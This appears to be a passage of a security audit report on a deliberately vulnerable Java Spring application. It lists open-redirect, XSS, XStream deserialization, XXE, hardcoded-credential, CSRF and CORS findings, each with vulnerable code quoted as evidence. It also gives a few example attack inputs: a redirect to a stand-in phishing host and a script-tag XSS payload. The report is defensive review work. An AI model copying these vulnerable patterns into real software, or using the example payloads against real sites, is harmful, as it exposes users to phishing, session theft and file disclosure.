### [MEDIUM] Open redirect via Spring view name `redirect:` prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the redirect view name with no validation. An attacker can supply an absolute external URL (e.g. `?url=https://evil.example/phish`) and the app will issue a redirect to it. This enables phishing/credential-harvesting and can be abused for OAuth/SSO redirect abuse.

### [MEDIUM] Open redirect via manually set Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The attacker-controlled `url` is placed verbatim into the `Location` header with a 301 status. Any external URL can be redirected to, enabling phishing and abuse of the application's trusted origin.

### [MEDIUM] Open redirect via `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` is called with the unvalidated user-supplied URL, producing an unrestricted 302 redirect to any external destination.

### [LOW] Unvalidated internal forward to attacker-controlled path
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-639
- **Evidence**:
```
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
} catch (Exception e) {
    e.printStackTrace();
}
```
- **Explanation**: The `url` parameter is passed directly to `getRequestDispatcher`, allowing the request to be forwarded to arbitrary internal paths within the application. Depending on the app's internal routing, this can expose internal endpoints or bypass intended access restrictions. (Note: absolute URLs cause an exception, which is swallowed and printed to logs.)

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the response body with no output encoding. An attacker can craft a URL such as `/xss/reflect?xss=<script>alert(1)</script>` and, when a victim visits it, the script executes in the victim's browser in the application's origin, enabling session theft, credential capture, or actions performed as the victim.

### [HIGH] Stored XSS via unescaped cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
```
- **Explanation**: User-controlled input is placed into a cookie without sanitization or encoding, and the cookie is not marked `HttpOnly`/`Secure`. The value is later read back and returned unescaped by `/stored/show` (line 57-59), so a stored payload such as `<script>alert(1)</script>` persists in the cookie and is reflected into the response body, executing in any browser that loads the endpoint. This enables persistent/stored XSS affecting returning users.

### [LOW] Cookie missing HttpOnly and Secure attributes
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
```
- **Explanation**: The cookie is created with no `HttpOnly`, `Secure`, or `SameSite` attributes. Because it is readable via JavaScript, any XSS (including the stored/reflected ones above) can exfiltrate it, and it is sent over plain HTTP without a Secure flag, increasing exposure.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XML deserialization via XStream with AnyTypePermission.ANY

- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The endpoint reads the raw request body and deserializes it with XStream while granting `AnyTypePermission.ANY`, which permits deserialization of arbitrary classes. An unauthenticated attacker can POST a crafted XML payload to `/xstream` that instantiates attacker-controlled gadget classes and triggers remote code execution (e.g., via known XStream gadget chains). The comment claiming a fix by updating XStream to 1.4.11 does not help because the permission is still set to ANY; the fix is to remove `AnyTypePermission.ANY`, restrict permitted classes, or avoid XStream for untrusted input.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE via XMLReaderFactory without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The endpoint parses attacker-controlled request body with a default XMLReader that allows external general/parameter entities and DOCTYPE declarations. An attacker can supply a DTD with external entities to read local files or trigger out-of-band requests.

### [HIGH] XXE via jdom2 SAXBuilder without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: Default SAXBuilder does not disable external entities; attacker-supplied XML with a malicious DTD is parsed, enabling local file disclosure / SSRF.

### [HIGH] XXE via dom4j SAXReader without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: Default SAXReader processes external entities; attacker-controlled XML can reference external resources, leading to file disclosure or out-of-band requests.

### [HIGH] XXE via SAXParserFactory without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: Default SAXParserFactory allows external entities and DOCTYPE; attacker-supplied XML can trigger XXE (file read / SSRF).

### [HIGH] XXE via Digester without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Default Digester parses attacker-controlled XML with external entities enabled, allowing XXE-based file disclosure or out-of-band requests.

### [HIGH] XXE via DocumentBuilderFactory with response-based data exfiltration
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: Default DocumentBuilderFactory allows external entities; the parsed document content is returned in the HTTP response (`buf.toString()`), so an attacker can exfiltrate local files (e.g., via `<!ENTITY>`) directly in the response body.

### [HIGH] XXE via XInclude-enabled DocumentBuilderFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
```
- **Explanation**: XInclude is enabled and external entities are not disabled; attacker-supplied XML can include arbitrary local/remote resources, and parsed content is logged/processed, enabling file disclosure.

### [HIGH] XXE via SAXParserFactory/XMLReader without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: Default factory/reader allows external entities; attacker-controlled XML triggers XXE.

### [HIGH] XXE via DocumentHelper.parseText without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: dom4j's DocumentHelper parses attacker-controlled XML with external entities enabled (per the code comment, only fixed in dom4j >= 2.1.1), enabling XXE file disclosure.

### [HIGH] XXE via xmlbeam @XBRead XPath payload binding (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
```
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: The xmlbeam library used for XPath-based payload binding parses attacker-supplied XML without disabling external entities, allowing XXE-based file disclosure/SSRF via the bound payload.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) via Apache POI XSSFWorkbook on untrusted upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled `.xlsx` file and parses it with `XSSFWorkbook` without disabling external entity processing or restricting the parser. With vulnerable Apache POI versions (≤3.10 per the file's own comment), a crafted OOXML document containing a malicious XML entity can cause the parser to resolve external entities, enabling file disclosure (e.g., reading local files such as `/etc/passwd`) and, in some configurations, denial of service. The attacker uploads the malicious workbook to `/ooxml/readxlsx` and the parsed content is returned in the response, exfiltrating the referenced data. The fix is to upgrade to POI ≥3.15 (or explicitly disable external entities / use a secure parser) and validate/sanitize the uploaded file.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) via xlsx-streamer parsing of untrusted multipart file
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint accepts an attacker-controlled `.xlsx` file and passes its stream directly to `StreamingReader` without disabling external entity processing or validating the input. With xlsx-streamer versions below 2.1.0, the underlying XML parser resolves external entities, so a crafted workbook (e.g., with a malicious `xl/workbook.xml` containing an external entity) can cause the server to read local files, exfiltrate data, or trigger out-of-band requests. The same vulnerable pattern is repeated in `main` at line 41. Fix by upgrading xlsx-streamer to >= 2.1.0 and/or disabling external entities/DTDs in the parser and validating/restricting uploads.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded credentials in source code
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Real-looking admin and user credentials (including an ADMIN-role account) are committed in plaintext in the source tree. Anyone with access to the repository or the compiled artifact can authenticate as `admin`. Passwords are also stored unhashed in the in-memory authentication manager (Spring's `inMemoryAuthentication()` with a raw string password is weak/legacy). Credentials must be externalized (e.g., environment/secret store) and hashed.

### [HIGH] CSRF protection disabled by default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31`
- **CWE**: CWE-352
- **Evidence**:
```
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The CSRF request matcher returns `false` (i.e., "do not require CSRF") whenever the `joychou.security.csrf.enabled` property is unset or false, and the field defaults to `false`. In that state, state-changing requests (POST/PUT/DELETE) are not CSRF-protected, allowing cross-site request forgery against authenticated users. CSRF protection should default to enabled, not disabled.

### [MEDIUM] CSRF exclusion list applied via configuration without validation
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:67`
- **CWE**: CWE-352
- **Evidence**:
```
.ignoringAntMatchers(csrfExcludeUrl)  // 不进行csrf校验的uri，多个uri使用逗号分隔
```
- **Explanation**: Any URL listed in `joychou.security.csrf.exclude.url` is exempt from CSRF validation. If the property is misconfigured (e.g., a broad ant pattern such as `/api/*` or `/**`), all state-changing endpoints under it become CSRF-vulnerable. The exclusion list is not validated or bounded, so a single misconfiguration silently disables CSRF protection for sensitive endpoints.

### [LOW] CORS allows credentials with a malformed origin entry
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942
- **Evidence**:
```
allowOrigins.add("joychou.org");
allowOrigins.add("https://test.joychou.me");
...
configuration.setAllowCredentials(true);
```
- **Explanation**: `"joychou.org"` lacks a scheme and is not a valid origin, so it will never match — the intended production origin is effectively not allowed, while `setAllowCredentials(true)` is enabled. If the intent was to allow that origin, the configuration is broken; if it is later "fixed" by adding a wildcard or a broad origin, credentialed CORS would be exposed. Origins should be exact, scheme-qualified values and the credentialed CORS scope should be kept minimal.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
